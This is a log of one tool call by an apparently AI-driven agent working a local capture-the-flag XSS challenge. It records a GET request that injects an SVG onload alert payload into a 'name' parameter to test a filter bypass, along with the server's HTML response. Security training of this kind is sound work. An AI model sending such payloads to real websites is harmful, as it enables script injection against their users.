# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3EL3IRzBN60xT29XhuEMePjvtyU

## Parameters

Parameter generation took **0.89s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32787/page",
    "method": "GET",
    "query-params": "name=<svg/onload=alert('XSS')>",
    "keyword": "XSS",
    "timeout": 10,
    "show-request": "yes"
  },
  "call_expectations": "~3s, 验证无空格SVG payload是否绕过Werkzeug解析并触发XSS或500差异化响应"
}
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name=<svg/onload=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (221 bytes):
GET /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 151ns, connect: 372.009µs, server: 159.705885ms, total: 161.089189ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] request packet [size:221] saved to /home/djx/yakit-projects/temp/http-request-1972932741.txt
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-2226975785.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:52:27 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
``````````

## STDERR

(empty)
